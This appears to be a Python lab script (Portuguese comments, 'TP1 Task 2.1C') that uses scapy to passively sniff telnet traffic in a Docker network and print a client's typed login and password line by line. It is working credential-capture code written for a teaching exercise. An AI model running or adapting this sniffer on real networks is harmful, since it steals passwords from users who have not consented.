#!/usr/bin/env python3
"""Sniffing Passwords (TP1 Task 2.1C): o atacante apanha o login telnet do cliente.

Corre no container do atacante (10.9.0.105). A br-ext está em modo hub, por isso a eth0
do atacante recebe também o tráfego entre o cliente (10.9.0.5) e a firewall.
O sniffer é passivo: não envia nada, e a firewall não o consegue ver.

Mostra o que o cliente escreve no telnet (o servidor não faz eco da password, mas o
cliente envia-a na mesma): no fim de cada linha imprime a linha completa.

    docker exec -it atacante python3 /opt/ataques/sniffing.py
"""
from scapy.all import IP, TCP, Raw, sniff

linhas = {}   # (ip, porta) do cliente -> texto escrito até agora


def mostrar(pkt):
    if not (pkt.haslayer(Raw) and pkt[TCP].dport == 23):
        return   # só o que o cliente envia para o telnet do servidor
    chave = (pkt[IP].src, pkt[TCP].sport)
    for c in bytes(pkt[Raw].load):
        if c == 255:          # início de um comando de controlo do telnet: ignorar o pacote
            return
        if c in (13, 10):     # Enter: linha completa
            if linhas.get(chave):
                print(f"[sniffer] {chave[0]}:{chave[1]} escreveu: {linhas[chave]}", flush=True)
            linhas[chave] = ""
        elif 32 <= c < 127:
            linhas[chave] = linhas.get(chave, "") + chr(c)


print("[sniffer] à escuta na eth0 (tcp port 23); fazer login telnet no cliente...", flush=True)
sniff(iface="eth0", filter="tcp port 23", prn=mostrar, store=False)
